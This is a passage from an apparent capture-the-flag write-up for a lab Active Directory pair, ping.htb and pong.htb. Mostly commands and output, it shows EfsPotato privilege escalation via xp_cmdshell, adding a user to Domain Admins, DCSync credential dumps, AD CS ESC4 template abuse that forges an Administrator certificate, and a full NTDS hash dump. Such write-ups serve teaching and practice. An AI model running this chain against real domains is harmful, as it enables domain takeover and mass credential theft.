This compiler is provided as part of the Microsoft (R) .NET Framework, but only supports language versions up to C# 5, which is no longer the latest version. For compilers that support newer versions of the C# programming language, see http://go.microsoft
.com/fwlink/?LinkID=533240
NULL
NULL
```

The exploit works. `EfsPotato` obtains an impersonation token from the `svc_sql` process and creates a process as `NT AUTHORITY\SYSTEM`.

```sh
SQL (pong\C.Adam  dbo@master)> xp_cmdshell C:\ProgramData\EfsPotato.exe whoami
output
--------------------------------------------------------------------------------
Exploit for EfsPotato(MS-EFSR EfsRpcEncryptFileSrv with SeImpersonatePrivilege local privalege escalation vulnerability).
Part of GMHs fuck Tools, Code By zcgonvh.
CVE-2021-36942 patch bypass (EfsRpcEncryptFileSrv method) + alternative pipes support by Pablo Martinez (@xassiz) [www.blackarrow.net]
NULL
[+] Current user: pong\svc_sql
[+] Pipe: \pipe\lsarpc
[!] binding ok (handle=7ae6a0)
[+] Get Token: 856
[!] process with pid: 2676 created.
==============================
nt authority\system
NULL
```

The reverse shell was not working reliably, but since we can execute commands as `NT AUTHORITY\SYSTEM` on `DC2.pong.htb`, we'll add our user to the `Domain Admins` group instead.

```sh
SQL (pong\C.Adam  dbo@master)> xp_cmdshell C:\ProgramData\EfsPotato.exe "net group ""Domain Admins"" c.carlssen /add"
output
--------------------------------------------------------------------------------
Exploit for EfsPotato(MS-EFSR EfsRpcEncryptFileSrv with SeImpersonatePrivilege local privalege escalation vulnerability).
Part of GMHs fuck Tools, Code By zcgonvh.
CVE-2021-36942 patch bypass (EfsRpcEncryptFileSrv method) + alternative pipes support by Pablo Martinez (@xassiz) [www.blackarrow.net]
NULL
[+] Current user: pong\svc_sql
[+] Pipe: \pipe\lsarpc
[!] binding ok (handle=72ed50)
[+] Get Token: 856
[!] process with pid: 1916 created.
==============================
The command completed successfully.
NULL
NULL
```

We'll verify that we are members of the group.

```sh
❯ KRB5CCNAME=C.Carlssen.ccache bloodyAD --host DC2.pong.htb -d pong.htb -k get object 'Domain Admins' --attr member

distinguishedName: CN=Domain Admins,CN=Users,DC=pong,DC=htb
member: CN=C.Carlssen,CN=Users,DC=pong,DC=htb; CN=Administrator,CN=Users,DC=pong,DC=htb
```

The LDAP authentication succeeds, confirming that the new Domain Admins membership is effective.

```sh
❯ nxc ldap DC2.pong.htb -u 'c.carlssen' -p 'A()DUJ!@414' -k
SMB         DC2.pong.htb    445    DC2              [*]  x64 (name:DC2) (domain:pong.htb) (signing:True) (SMBv1:False) (NTLM:False) (DC:True)
SMB         DC2.pong.htb    445    DC2              [+] PONG.HTB\C.Carlssen:A()DUJ!@414 (S3x!)
```

---
## Shell as Domain Admin on DC1.ping.htb
### Foreign Security Principal Enumeration

Now we need to find a way to pivot back to `DC1.ping.htb`.

Remember the **Foreign Security Principal** in `CA MANAGERS@PING.HTB`. After combining both JSON files, DACLhound resolves it correctly and shows that `R.Martinelli@PONG.HTB` is a member of `CA MANAGERS@PING.HTB`. This gives us a privilege-escalation path back to `DC1.ping.htb` through **AD CS ESC4**.

![image](/assets/img/writeups/htb-pingpong/Pasted image 20261111005544.png)


We'll confirm this from `DC1.ping.htb`.

```powershell
*Evil-WinRM* PS C:\ProgramData> net localgroup "CA Managers"
Alias name     CA Managers
Comment

Members

-------------------------------------------------------------------------------
M.Wallace
P.Paul
pong\R.Martinelli
The command completed successfully.
```

---
### Abusing AD CS ESC4 Against PING

We'll perform a targeted DCSync on `DC2.pong.htb` to obtain `R.Martinelli`'s Kerberos keys.


```sh
❯ KRB5CCNAME=C.Carlssen.ccache nxc smb DC2.pong.htb --use-kcache --ntds --user R.Martinelli --kerberos-keys
SMB         DC2.pong.htb    445    DC2              [*]  x64 (name:DC2) (domain:pong.htb) (signing:True) (SMBv1:False) (NTLM:False) (DC:True)
SMB         DC2.pong.htb    445    DC2              [+] PONG.HTB\C.Carlssen from ccache (S3x!)
SMB         DC2.pong.htb    445    DC2              [+] Dumping the NTDS, this could take a while so go grab a redbull...
SMB         DC2.pong.htb    445    DC2              R.Martinelli:1124:aad3b435b51404eeaad3b435b51404ee:d60fc26a0569b953a5cebd1392232630:::
SMB         DC2.pong.htb    445    DC2              [*] Kerberos keys:
SMB         DC2.pong.htb    445    DC2              R.Martinelli:aes256-cts-hmac-sha1-96:61e48d17cfe9507a3095dfb84b218a4b803aa0984b123e432bc2a40fc5f7fe98
SMB         DC2.pong.htb    445    DC2              R.Martinelli:aes128-cts-hmac-sha1-96:14f94b4b3deaabde802460945a2079e9
SMB         DC2.pong.htb    445    DC2              R.Martinelli:des-cbc-md5:8c437f1f578f3b3b
SMB         DC2.pong.htb    445    DC2              [*] Trust keys:
SMB         DC2.pong.htb    445    DC2              ping.htb (Incoming):rc4_hmac:6b26c818e5ac50c43c031720f844ba1f
SMB         DC2.pong.htb    445    DC2              ping.htb (Incoming):aes256-cts-hmac-sha1-96:7f60cf7f9e819951cab544e77efe14b099e1a78aa2240c8cfc37c0b650a8f64a
SMB         DC2.pong.htb    445    DC2              ping.htb (Incoming):aes256-cts-hmac-sha1-96 (trust account):409e7b2aa8d17dbdcb4aac29876c694aa105f57fc28b4ef7616c559d4e6e52e3
SMB         DC2.pong.htb    445    DC2              ping.htb (Incoming):aes128-cts-hmac-sha1-96:68d9cccc34a56bfac54cb726031262c7
SMB         DC2.pong.htb    445    DC2              ping.htb (Incoming):aes128-cts-hmac-sha1-96 (trust account):66c4bbed961c94d6479b6631922251a4
SMB         DC2.pong.htb    445    DC2              ping.htb (Outgoing):rc4_hmac:98d8af55bbcc9cf8e364bd5a19860487
SMB         DC2.pong.htb    445    DC2              ping.htb (Outgoing):aes256-cts-hmac-sha1-96:c3e84c279943a0bb696e71ad57b7fa9eb25231c0d5958a3bb83156e3b6e6828d
SMB         DC2.pong.htb    445    DC2              ping.htb (Outgoing):aes256-cts-hmac-sha1-96 (trust account):578296b7ea2fa0728b82a35b5fc093595c7904dc3a54ec60eacc8713a5eac7c2
SMB         DC2.pong.htb    445    DC2              ping.htb (Outgoing):aes128-cts-hmac-sha1-96:27367348c26543d50254594f3b1a4458
SMB         DC2.pong.htb    445    DC2              ping.htb (Outgoing):aes128-cts-hmac-sha1-96 (trust account):077ca898976276e136bb4966021dfcff
SMB         DC2.pong.htb    445    DC2              [+] Dumped 11 NTDS hashes to /root/.nxc/logs/ntds/DC2_DC2.pong.htb_2026-11-11_085744.ntds of which 1 were added to the database
SMB         DC2.pong.htb    445    DC2              [+] Dumped 3 Kerberos keys to /root/.nxc/logs/ntds/DC2_DC2.pong.htb_2026-11-11_085744.ntds.kerberos
SMB         DC2.pong.htb    445    DC2              [*] To extract only enabled accounts from the output file, run the following command:
SMB         DC2.pong.htb    445    DC2              [*] grep -iv disabled /root/.nxc/logs/ntds/DC2_DC2.pong.htb_2026-11-11_085744.ntds | cut -d ':' -f1
```

We'll request a TGT for `R.Martinelli`.

```sh
❯ getTGT.py pong.htb/'R.Martinelli' -aesKey 61e48d17cfe9507a3095dfb84b218a4b803aa0984b123e432bc2a40fc5f7fe98 -dc-ip 192.168.2.2
Impacket v0.14.0.dev0+20261104.142624.0b3ef2b - Copyright Fortra, LLC and its affiliated companies

[*] Saving ticket in R.Martinelli.ccache
```

---
#### Via Certipy

The next command intentionally targets `DC1.ping.htb` while routing authentication through the PONG DC. `Certipy` can enumerate the `PING CA` through the trust. The relevant result is `SmartcardAuthentication`: `CA Managers` has dangerous template permissions, so a member of that group can modify the template and then request a client-authentication certificate for another SID.

```sh
❯ KRB5CCNAME=R.Martinelli.ccache certipy find -u R.Martinelli@pong.htb -sid S-1-5-21-2410575906-3092493790-2123333151-1124 -k -no-pass -dc-ip 192.168.2.2 -dc-host DC2.pong.htb -target DC1.ping.htb -target-ip $DC_IP -dns-tcp -stdout -vulnerable
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[-] Could not find user 'R.MARTINELLI'
[*] Finding certificate templates
[*] Found 35 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 13 enabled certificate templates
[*] Finding issuance policies
[*] Found 20 issuance policies
[*] Found 1 OID linked to a template
[*] Retrieving CA configuration for 'ping-DC1-CA' via RRP
[*] Successfully retrieved CA configuration for 'ping-DC1-CA'
[*] Checking web enrollment for CA 'ping-DC1-CA' @ 'dc1.ping.htb'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : ping-DC1-CA
    DNS Name                            : dc1.ping.htb
    Certificate Subject                 : CN=ping-DC1-CA, DC=ping, DC=htb
    Certificate Serial Number           : 6F8E726EEFA64B894CE82D498BC27632
    Certificate Validity Start          : 2026-04-20 18:54:41+00:00
    Certificate Validity End            : 2126-04-20 19:04:41+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : PING.HTB\Administrators
      Access Rights
        ManageCa                        : PING.HTB\Administrators
                                          PING.HTB\Domain Admins
                                          PING.HTB\Enterprise Admins
        ManageCertificates              : PING.HTB\Administrators
                                          PING.HTB\Domain Admins
                                          PING.HTB\Enterprise Admins
        Enroll                          : PING.HTB\Authenticated Users
Certificate Templates
  0
    Template Name                       : SmartcardAuthentication
    Display Name                        : Smartcard Authentication
    Certificate Authorities             : ping-DC1-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : False
    Certificate Name Flag               : SubjectAltRequireUpn
                                          SubjectRequireEmail
                                          SubjectRequireDirectoryPath
    Enrollment Flag                     : IncludeSymmetricAlgorithms
                                          PublishToDs
                                          AutoEnrollment
    Private Key Flag                    : ExportableKey
    Extended Key Usage                  : Client Authentication
                                          Secure Email
                                          Encrypting File System
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 100 years
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2026-01-17T15:39:18+00:00
    Template Last Modified              : 2026-01-17T15:39:37+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : PING.HTB\Domain Admins
                                          PING.HTB\Enterprise Admins
      Object Control Permissions
        Owner                           : PING.HTB\Administrator
        Full Control Principals         : PING.HTB\Domain Admins
                                          PING.HTB\Enterprise Admins
        Write Owner Principals          : PING.HTB\Domain Admins
                                          PING.HTB\Enterprise Admins
        Write Dacl Principals           : PING.HTB\Domain Admins
                                          PING.HTB\Enterprise Admins
        Write Property Enroll           : PING.HTB\Domain Admins
                                          PING.HTB\Enterprise Admins
    [+] User ACL Principals             : PING.HTB\CA Managers
    [!] Vulnerabilities
      ESC4                              : User has dangerous permissions.
```

We can follow these steps: [AD CS - ESC4](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc4-template-hijacking). The template is now writable by the authenticated-principal SID and retains client authentication while allowing the subject configuration needed for the request.

```sh
❯ KRB5CCNAME=R.Martinelli.ccache certipy template -u R.Martinelli@pong.htb -k -no-pass -dc-ip 192.168.2.2 -dc-host DC2.pong.htb -target DC1.ping.htb -target-ip $DC_IP -dns-tcp -template 'SmartcardAuthentication' -write-default-configuration
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Saving current configuration to 'SmartcardAuthentication.json'
[*] Wrote current configuration for 'SmartcardAuthentication' to 'SmartcardAuthentication.json'
[*] Updating certificate template 'SmartcardAuthentication'
[*] Replacing:
[*]     nTSecurityDescriptor: b'\x01\x00\x04\x9cD\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x14\x00\x00\x00\x02\x000\x00\x02\x00\x00\x00\x00\x00\x14\x00\xff\x01\x0f\x00\x01\x01\x00\x00\x00\x00\x00\x05\x0b\x00\x00\x00\x00\x00\x14\x00\x94\x00\x02\x00\x01\x01\x00\x00\x00\x00\x00\x05\x0b\x00\x00\x00\x01\x01\x00\x00\x00\x00\x00\x05\x0b\x00\x00\x00'
[*]     flags: 66104
[*]     pKIDefaultKeySpec: 2
[*]     pKIKeyUsage: b'\x86\x00'
[*]     pKIMaxIssuingDepth: -1
[*]     pKICriticalExtensions: ['2.5.29.19', '2.5.29.15']
[*]     pKIExpirationPeriod: b'\x00@9\x87.\xe1\xfe\xff'
[*]     pKIExtendedKeyUsage: ['1.3.6.1.5.5.7.3.2']
[*]     pKIDefaultCSPs: ['2,Microsoft Base Cryptographic Provider v1.0', '1,Microsoft Enhanced Cryptographic Provider v1.0']
[*]     msPKI-Enrollment-Flag: 0
[*]     msPKI-Private-Key-Flag: 16
[*]     msPKI-Certificate-Name-Flag: 1
[*]     msPKI-Certificate-Application-Policy: ['1.3.6.1.5.5.7.3.2']
Are you sure you want to apply these changes to 'SmartcardAuthentication'? (y/N): y
[*] Successfully updated 'SmartcardAuthentication'
```

The `SmartcardAuthentication` template has been modified successfully. Since it supports client authentication, we'll now request a certificate while supplying the UPN and SID of the `PING` `Administrator`.

```sh
❯ KRB5CCNAME=R.Martinelli.ccache certipy req -u R.Martinelli@pong.htb -k -no-pass -dc-ip 192.168.2.2 -dc-host DC2.pong.htb -target DC1.ping.htb -target-ip $DC_IP -dns-tcp -ca 'ping-DC1-CA' -template 'SmartcardAuthentication' -upn Administrator@$DOMAIN -sid S-1-5-21-750635624-2058721901-1932338391-500
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 21
[*] Successfully requested certificate
[*] Got certificate with UPN 'Administrator@ping.htb'
[*] Certificate object SID is 'S-1-5-21-750635624-2058721901-1932338391-500'
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

The certificate is enough to obtain a TGT, so there is no need to rely on NTLM or the recovered hash. We authenticate the PFX and save the resulting ticket as `administrator.ccache`.

```sh
❯ certipy auth -pfx administrator.pfx -username Administrator -domain ping.htb -dc-ip $DC_IP
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'Administrator@ping.htb'
[*]     SAN URL SID: 'S-1-5-21-750635624-2058721901-1932338391-500'
[*]     Security Extension SID: 'S-1-5-21-750635624-2058721901-1932338391-500'
[*] Using principal: 'administrator@ping.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@ping.htb': aad3b435b51404eeaad3b435b51404ee:63905deb12b527aadfdbc26d3f423eff
```

`Certipy` confirms the certificate identity, obtains the Administrator TGT and recovers the NT hash. The `.ccache` is the proof we need for Kerberos SMB and WinRM access to `DC1.ping.htb`.

If `certipy` does not work, we can use **bloodyAD** instead.

---
#### Via bloodyAD

If the direct `certipy` fails, we can use `bloodyAD` to abuse the same `ESC4` condition. First, we'll inspect the `SmartcardAuthentication` template and verify its certificate name flags.

The value 65537 includes the flag that allows the enrollee to supply the certificate subject. This is required because the certificate request will specify the UPN and SID of the `PING Administrator`.

```sh
❯ KRB5CCNAME=R.Martinelli.ccache bloodyAD --host DC1.ping.htb -k -d pong.htb get object 'CN=SMARTCARDAUTHENTICATION,CN=CERTIFICATE TEMPLATES,CN=PUBLIC KEY SERVICES,CN=SERVICES,CN=CONFIGURATION,DC=PING,DC=HTB' --attr msPKI-Certificate-Name-Flag

distinguishedName: CN=SMARTCARDAUTHENTICATION,CN=CERTIFICATE TEMPLATES,CN=PUBLIC KEY SERVICES,CN=SERVICES,CN=CONFIGURATION,DC=PING,DC=HTB
msPKI-Certificate-Name-Flag: 65537
```

Next, we'll grant GenericAll over the certificate template to S-1-5-11, which represents Authenticated Users. This means that any authenticated domain user, including c.roberts, will be able to modify the template.

```sh
❯ KRB5CCNAME=R.Martinelli.ccache bloodyAD --host DC1.ping.htb -k -d pong.htb add genericAll 'CN=SMARTCARDAUTHENTICATION,CN=CERTIFICATE TEMPLATES,CN=PUBLIC KEY SERVICES,CN=SERVICES,CN=CONFIGURATION,DC=PING,DC=HTB' 'S-1-5-11'
[+] S-1-5-11 has now GenericAll on CN=SMARTCARDAUTHENTICATION,CN=CERTIFICATE TEMPLATES,CN=PUBLIC KEY SERVICES,CN=SERVICES,CN=CONFIGURATION,DC=PING,DC=HTB
```

The ACL modification succeeds, so the template is now writable by authenticated users. We can use the original `C.ROBERTS@PING.HTB` credentials to request a new Kerberos ticket in the `PING.HTB` forest.

```sh
❯ getTGT.py 'ping.htb'/'c.roberts':'AssumedBreach123' -dc-ip $IP
Impacket v0.13.0.dev0+20250717.182627.84ebce48 - Copyright Fortra, LLC and its affiliated companies

[*] Saving ticket in c.roberts.ccache
```

The TGT is saved as `c.roberts.ccache`. We'll use this ticket to authenticate to the `PING CA` and request a certificate while supplying the Administrator UPN and SID.

```sh
❯ KRB5CCNAME=c.roberts.ccache certipy req -k -no-pass -dc-ip 192.168.2.1 -target DC1.ping.htb -ca 'ping-DC1-CA' -template SmartcardAuthentication -upn 'Administrator@ping.htb' -sid 'S-1-5-21-750635624-2058721901-1932338391-500'
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[!] DC host (-dc-host) not specified and Kerberos authentication is used. This might fail
[*] Requesting certificate via RPC
[*] Request ID is 19
[*] Successfully requested certificate
[*] Got certificate with UPN 'Administrator@ping.htb'
[*] Certificate object SID is 'S-1-5-21-750635624-2058721901-1932338391-500'
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

The CA issues ``administrator.pfx with the UPN and SID of the `PING Administrator`. This certificate can now be used for PKINIT authentication.

We'll authenticate the certificate with `certipy auth` to obtain an Administrator TGT and recover the account's NT hash.

```sh
❯ certipy auth -pfx administrator.pfx -domain ping.htb -dc-ip $DC_IP
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'Administrator@ping.htb'
[*]     SAN URL SID: 'S-1-5-21-750635624-2058721901-1932338391-500'
[*]     Security Extension SID: 'S-1-5-21-750635624-2058721901-1932338391-500'
[*] Using principal: 'administrator@ping.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@ping.htb': aad3b435b51404eeaad3b435b51404ee:63905deb12b527aadfdbc26d3f423eff
```

Since NTLM authentication is disabled, we'll use this Kerberos cache for the final access checks.

We'll first validate the Administrator ticket against the SMB service on `DC1.ping.htb`.

```sh
❯ KRB5CCNAME=administrator.ccache nxc smb DC1.ping.htb --use-kcache
SMB         DC1.ping.htb    445    DC1              [*]  x64 (name:DC1) (domain:ping.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         DC1.ping.htb    445    DC1              [+] PING.HTB\administrator from ccache (S3x!)
```

SMB accepts the Administrator ccache, confirming that the certificate identity provides valid Kerberos authentication against the `PING` Domain Controller.

Finally, we'll use the same ccache to connect over WinRM and read the `root.txt` flag.

```sh
❯ KRB5CCNAME=administrator.ccache evil-winrm -i DC1.ping.htb -r ping.htb

Evil-WinRM shell v3.7

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\Administrator\Documents> type ../Desktop/root.txt
d2b00fe058711f7faa7cc8c74bda6a44
```

With Domain Administrator privileges, the final `--ntds --kerberos-keys` request performs a DCSync dump against `DC1.ping.htb`. It recovers the `PING` NTLM hashes, Kerberos keys for domain accounts and the machine/trust accounts, which confirms full domain compromise.

```sh
❯ KRB5CCNAME=administrator.ccache nxc smb DC1.ping.htb --use-kcache --ntds --kerberos-keys
SMB         DC1.ping.htb    445    DC1              [*]  x64 (name:DC1) (domain:ping.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         DC1.ping.htb    445    DC1              [+] PING.HTB\administrator from ccache (S3x!)
SMB         DC1.ping.htb    445    DC1              [+] Dumping the NTDS, this could take a while so go grab a redbull...
SMB         DC1.ping.htb    445    DC1              Administrator:500:aad3b435b51404eeaad3b435b51404ee:63905deb12b527aadfdbc26d3f423eff:::
SMB         DC1.ping.htb    445    DC1              Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
SMB         DC1.ping.htb    445    DC1              krbtgt:502:aad3b435b51404eeaad3b435b51404ee:d03746770b64696128d1f91b0617aa63:::
SMB         DC1.ping.htb    445    DC1              M.Russell:2610:aad3b435b51404eeaad3b435b51404ee:f5db5f47f097ab021ee98a30e242ac5e:::
SMB         DC1.ping.htb    445    DC1              G.Lorents:2611:aad3b435b51404eeaad3b435b51404ee:b455ecc1652c11cd5f66e95f39e71b23:::
SMB         DC1.ping.htb    445    DC1              Z.Iskam:2612:aad3b435b51404eeaad3b435b51404ee:e50d980fda4d49a973b4327d370f97d1:::
SMB         DC1.ping.htb    445    DC1              M.Wallace:2613:aad3b435b51404eeaad3b435b51404ee:56d180be2dbf58b6b6409ff3b7882e29:::
SMB         DC1.ping.htb    445    DC1              P.Paul:2614:aad3b435b51404eeaad3b435b51404ee:5ce178304d579bc1327d5b3d561760ef:::
SMB         DC1.ping.htb    445    DC1              A.Gordon:2615:aad3b435b51404eeaad3b435b51404ee:48537e9b0cc712176fdb92e813cb5058:::
SMB         DC1.ping.htb    445    DC1              P.Klain:2616:aad3b435b51404eeaad3b435b51404ee:d85a2e328ee4eac26e76e6f02cb31ba6:::
SMB         DC1.ping.htb    445    DC1              C.Roberts:2617:aad3b435b51404eeaad3b435b51404ee:2475be69d40e815588a85fd89c7a439d:::
SMB         DC1.ping.htb    445    DC1              S.Zhoski:2629:aad3b435b51404eeaad3b435b51404ee:361eddef6f02ae10a6313c07937ada22:::
SMB         DC1.ping.htb    445    DC1              R.Miller:2630:aad3b435b51404eeaad3b435b51404ee:e220860233958f586ba756cb85676286:::
SMB         DC1.ping.htb    445    DC1              A.Adam:2631:aad3b435b51404eeaad3b435b51404ee:b61722e29b5b22f4a4ad7b74e33c9f71:::
SMB         DC1.ping.htb    445    DC1              R.Robins:2632:aad3b435b51404eeaad3b435b51404ee:a7020eb3d35dd57f2d17aa1606c2aa40:::
SMB         DC1.ping.htb    445    DC1              P.Pollek:2633:aad3b435b51404eeaad3b435b51404ee:274a7166a54f86ee23a1ce06d89646e4:::
SMB         DC1.ping.htb    445    DC1              O.Plinski:2634:aad3b435b51404eeaad3b435b51404ee:88e28600eb3b73747ff18038fde405bd:::
SMB         DC1.ping.htb    445    DC1              V.Vodomir:2635:aad3b435b51404eeaad3b435b51404ee:82ff8a589f262eb311fd105c241d5c9b:::
SMB         DC1.ping.htb    445    DC1              D.MacKenzie:2637:aad3b435b51404eeaad3b435b51404ee:fb1027889ab135ce616421bc56464f1f:::
SMB         DC1.ping.htb    445    DC1              P.Vandeval:2638:aad3b435b51404eeaad3b435b51404ee:9200f377c51934d7a32a8b854bab10b5:::
SMB         DC1.ping.htb    445    DC1              T.Yang:2639:aad3b435b51404eeaad3b435b51404ee:3ffb8b304717ac77ad5ad50e4e62133e:::
SMB         DC1.ping.htb    445    DC1              N.Neri:2640:aad3b435b51404eeaad3b435b51404ee:43fa93d482aa6c2024d22e0c42f3845f:::
SMB         DC1.ping.htb    445    DC1              W.Williams:2641:aad3b435b51404eeaad3b435b51404ee:6f2e39ca814870c04acbeb11496ddead:::
SMB         DC1.ping.htb    445    DC1              K.Podroski:2642:aad3b435b51404eeaad3b435b51404ee:384ea7cc156e71cc99df84270667bb58:::
SMB         DC1.ping.htb    445    DC1              G.James:2643:aad3b435b51404eeaad3b435b51404ee:bf7407879e81380e204200430d68efd6:::
SMB         DC1.ping.htb    445    DC1              DC1$:1000:aad3b435b51404eeaad3b435b51404ee:238f779053e6dc0de47b2aa15089023e:::
SMB         DC1.ping.htb    445    DC1              gMSA$:2622:aad3b435b51404eeaad3b435b51404ee:13bb99f6205af6bec63d7fe5b4dc7ef5:::
SMB         DC1.ping.htb    445    DC1              pong$:2601:aad3b435b51404eeaad3b435b51404ee:98d8af55bbcc9cf8e364bd5a19860487:::
SMB         DC1.ping.htb    445    DC1              [*] Kerberos keys:
SMB         DC1.ping.htb    445    DC1              Administrator:aes256-cts-hmac-sha1-96:fe77eaeb511e1cf9accc7cae69321ebb80ba330c4f115b34702923f2714d4496
SMB         DC1.ping.htb    445    DC1              Administrator:aes128-cts-hmac-sha1-96:78f0835c4f0c282b86fb8c48774aaee4
SMB         DC1.ping.htb    445    DC1              Administrator:des-cbc-md5:4ca2da0df40eb9f2
SMB         DC1.ping.htb    445    DC1              krbtgt:aes256-cts-hmac-sha1-96:a03b3916abf658bc767fe27655892185cf3ce223ed3425fafa759e7b77e73296
SMB         DC1.ping.htb    445    DC1              krbtgt:aes128-cts-hmac-sha1-96:3ad16baca3a7f27bcd79a3e0bd496df8
SMB         DC1.ping.htb    445    DC1              krbtgt:des-cbc-md5:c4f7cd83e3255e89
SMB         DC1.ping.htb    445    DC1              M.Russell:aes256-cts-hmac-sha1-96:9f7b96c3537b8b5d7475e0867768748931bb53d4f89da2ed6b7cc2a7e17c7932
SMB         DC1.ping.htb    445    DC1              M.Russell:aes128-cts-hmac-sha1-96:32e04cd9d373c5435a18bf3aa7100b1b
SMB         DC1.ping.htb    445    DC1              M.Russell:des-cbc-md5:1ceff468a83468fb
SMB         DC1.ping.htb    445    DC1              G.Lorents:aes256-cts-hmac-sha1-96:8391070b6cf0acf56bc66db54f14745e2089dbc5d0390bd2cffd824a203fbad7
SMB         DC1.ping.htb    445    DC1              G.Lorents:aes128-cts-hmac-sha1-96:89075f56b9e987a8b5fa92825c719c3c
SMB         DC1.ping.htb    445    DC1              G.Lorents:des-cbc-md5:9d68348c106831e5
SMB         DC1.ping.htb    445    DC1              Z.Iskam:aes256-cts-hmac-sha1-96:4f6a9bff5e79bdeae577e854c81b492d3b81d563f3634ffca5b0fb8dcc67773f
SMB         DC1.ping.htb    445    DC1              Z.Iskam:aes128-cts-hmac-sha1-96:dc6bb8df891d871052f9a3908598fef5
SMB         DC1.ping.htb    445    DC1              Z.Iskam:des-cbc-md5:76d0794320cb51e3
SMB         DC1.ping.htb    445    DC1              M.Wallace:aes256-cts-hmac-sha1-96:905043bf92e100b05c9a797b970c938dc980339b071b88a603862bfdfc701eb8
SMB         DC1.ping.htb    445    DC1              M.Wallace:aes128-cts-hmac-sha1-96:9b7c1c52bbb0659ed47fcdb0724ec659
SMB         DC1.ping.htb    445    DC1              M.Wallace:des-cbc-md5:dc7c10bf453bcd98
SMB         DC1.ping.htb    445    DC1              P.Paul:aes256-cts-hmac-sha1-96:1a62f105880eb7fccb92f1c9e2ec49bfe14aad6ac26bee03cd494efcb915648d
SMB         DC1.ping.htb    445    DC1              P.Paul:aes128-cts-hmac-sha1-96:046f3ecb73c3fc1bf117569e1b708aee
SMB         DC1.ping.htb    445    DC1              P.Paul:des-cbc-md5:e3c70ddaa43e2c7c
SMB         DC1.ping.htb    445    DC1              A.Gordon:aes256-cts-hmac-sha1-96:ae39417793a392c16768871139ecc5aa23bc79e9f6f2a0a3ea5e2a3e631cde0b
SMB         DC1.ping.htb    445    DC1              A.Gordon:aes128-cts-hmac-sha1-96:d3f492c94349547e7a02cd7f0cc8243c
SMB         DC1.ping.htb    445    DC1              A.Gordon:des-cbc-md5:0407bca7d302546d
SMB         DC1.ping.htb    445    DC1              P.Klain:aes256-cts-hmac-sha1-96:be46cbb3ced7710db317a61cd1deb69493f0185f67318c157049595968db2fba
SMB         DC1.ping.htb    445    DC1              P.Klain:aes128-cts-hmac-sha1-96:9c3eb1fc0abbd12d49dc4e08db81cddf
SMB         DC1.ping.htb    445    DC1              P.Klain:des-cbc-md5:2376e69b19fb1010
SMB         DC1.ping.htb    445    DC1              C.Roberts:aes256-cts-hmac-sha1-96:1287d579478f88538aaac2163b8d957e7a79c7db2a2068415117b61b830d7a69
SMB         DC1.ping.htb    445    DC1              C.Roberts:aes128-cts-hmac-sha1-96:16cf180098a467799138d5ff4f150766
SMB         DC1.ping.htb    445    DC1              C.Roberts:des-cbc-md5:8afe04fb760d2a8f
SMB         DC1.ping.htb    445    DC1              S.Zhoski:aes256-cts-hmac-sha1-96:525c7eda035297ee847966df8a745e7c3f40bad31862cb0423e7ce0615ecd680
SMB         DC1.ping.htb    445    DC1              S.Zhoski:aes128-cts-hmac-sha1-96:43a40dcce3b2ff1b578b541dfc12a34c
SMB         DC1.ping.htb    445    DC1              S.Zhoski:des-cbc-md5:07b620f8ef804f91
SMB         DC1.ping.htb    445    DC1              R.Miller:aes256-cts-hmac-sha1-96:7353a74aa1e3022f8abc663dcfe84e5b878241f9d4254902e6858f734d8996f9
SMB         DC1.ping.htb    445    DC1              R.Miller:aes128-cts-hmac-sha1-96:81c1c0c096d6c85e915464535ee563b6
SMB         DC1.ping.htb    445    DC1              R.Miller:des-cbc-md5:c81392bc5b73202c
SMB         DC1.ping.htb    445    DC1              A.Adam:aes256-cts-hmac-sha1-96:04091ced1b57eff1ce441d89823e440ce36ed842a4ca25855ef6d3695b746905
SMB         DC1.ping.htb    445    DC1              A.Adam:aes128-cts-hmac-sha1-96:7e1cbb5f3508de3379c5c29d2a8e22bd
SMB         DC1.ping.htb    445    DC1              A.Adam:des-cbc-md5:85b075131c9b20e6
SMB         DC1.ping.htb    445    DC1              R.Robins:aes256-cts-hmac-sha1-96:a8aa4a1a7b516dc5fb66d4cb4b92586592ad9f8c8aeb441d8a726ffecd714197
